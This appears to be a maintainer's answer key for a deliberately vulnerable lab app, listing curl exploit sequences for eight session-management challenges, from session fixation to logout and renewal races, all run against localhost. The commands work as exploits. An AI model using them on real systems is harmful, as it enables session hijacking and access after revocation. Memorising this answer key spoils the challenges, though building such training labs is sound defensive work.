# Northwind Workspace — Maintainer Solution Reference

Not linked from the application. For maintainers verifying challenge
quality or writing regression tests. All commands assume the app is
reachable at `http://localhost:4003`.

## SESS-C-EASY-01 — Session Fixation

```bash
curl -s -X POST http://localhost:4003/challenges/session-fixation/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"maria@northwind.lab","password":"Maria#2024","existingToken":"attackerchosen1234"}'

curl -s http://localhost:4003/challenges/session-fixation/account \
  -H 'Cookie: sess_fixation=attackerchosen1234'
# → 200, profile page for maria
```

## SESS-C-EASY-02 — Logout Doesn't Invalidate the Session

```bash
RESP=$(curl -si -X POST http://localhost:4003/challenges/logout-flaw/api/login \
  -H 'Content-Type: application/json' -d '{"email":"maria@northwind.lab","password":"Maria#2024"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

curl -s -X POST http://localhost:4003/challenges/logout-flaw/api/logout -H "Cookie: $COOKIE"
curl -s http://localhost:4003/challenges/logout-flaw/api/whoami -H "Cookie: $COOKIE"
# → 200, still authenticated
```

## SESS-C-MED-01 — Session Expiration Not Enforced

```bash
RESP=$(curl -si -X POST http://localhost:4003/challenges/no-expiry/api/login \
  -H 'Content-Type: application/json' -d '{"email":"maria@northwind.lab","password":"Maria#2024"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)
sleep 5
curl -s http://localhost:4003/challenges/no-expiry/api/whoami -H "Cookie: $COOKIE"
# → 200, "pastPolicy": true
```

## SESS-C-MED-02 — "Sign Out Other Devices" Is a No-Op

```bash
A=$(curl -s -X POST http://localhost:4003/challenges/signout-others/api/login \
  -H 'Content-Type: application/json' -d '{"email":"maria@northwind.lab","password":"Maria#2024"}' | jq -r .token)
B=$(curl -s -X POST http://localhost:4003/challenges/signout-others/api/login \
  -H 'Content-Type: application/json' -d '{"email":"maria@northwind.lab","password":"Maria#2024"}' | jq -r .token)

curl -s -X POST http://localhost:4003/challenges/signout-others/api/sign-out-others \
  -H "X-Debug-Token: $A"
curl -s http://localhost:4003/challenges/signout-others/api/whoami -H "X-Debug-Token: $B"
# → 200, device B still signed in
```

## SESS-C-HARD-01 — Stale Role Cached in the Session

```bash
RESP=$(curl -si -X POST http://localhost:4003/challenges/stale-role/api/login \
  -H 'Content-Type: application/json' -d '{"email":"contractor@northwind.lab","password":"Contract0r!"}')
COOKIE=$(echo "$RESP" | grep -i '^set-cookie' | cut -d';' -f1 | cut -d' ' -f2)

curl -s -X POST http://localhost:4003/challenges/stale-role/api/revoke-access
curl -s http://localhost:4003/challenges/stale-role/admin-area -H "Cookie: $COOKIE"
# → 200, admin area still reachable
```

## SESS-C-HARD-02 — Logout Invalidates Only One of Two Tokens

```bash
RESP=$(curl -s -X POST http://localhost:4003/challenges/dual-cookie-logout/api/login \
  -H 'Content-Type: application/json' -d '{"email":"legacy-user@northwind.lab","password":"Legacy#2024"}')
LEGACY=$(echo "$RESP" | jq -r .legacyToken); CURRENT=$(echo "$RESP" | jq -r .currentToken)

curl -s -X POST http://localhost:4003/challenges/dual-cookie-logout/api/logout \
  -H 'Content-Type: application/json' -d "{\"currentToken\":\"$CURRENT\"}"
curl -s http://localhost:4003/challenges/dual-cookie-logout/api/whoami -H "X-Legacy-Token: $LEGACY"
# → 200, legacy token still works
```

## SESS-C-EXPERT-01 — Session Resurrected via Renew/Logout Race

```bash
TOKEN=$(curl -s -X POST http://localhost:4003/challenges/renew-race/api/login \
  -H 'Content-Type: application/json' -d '{"email":"maria@northwind.lab","password":"Maria#2024"}' | jq -r .token)

curl -s -X POST http://localhost:4003/challenges/renew-race/api/renew \
  -H 'Content-Type: application/json' -d "{\"token\":\"$TOKEN\"}" &
curl -s -X POST http://localhost:4003/challenges/renew-race/api/logout \
  -H 'Content-Type: application/json' -d "{\"token\":\"$TOKEN\"}" &
wait

curl -s http://localhost:4003/challenges/renew-race/api/whoami -H "X-Token: $TOKEN"
# → 200, session survived its own logout
```

## SESS-C-EXPERT-02 — Concurrent-Session Quota Bypass

```bash
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:4003/challenges/quota-bypass/api/login \
    -H 'Content-Type: application/json' \
    -d '{"email":"maria@northwind.lab","password":"Maria#2024"}' &
done
wait

curl -s "http://localhost:4003/challenges/quota-bypass/api/active-count?email=maria@northwind.lab"
# → {"count": >3, "limit": 3}
```

---

All eight exploit paths above are exercised automatically by
`tests/regression/northwind-workspace.test.mjs` at the repository root.
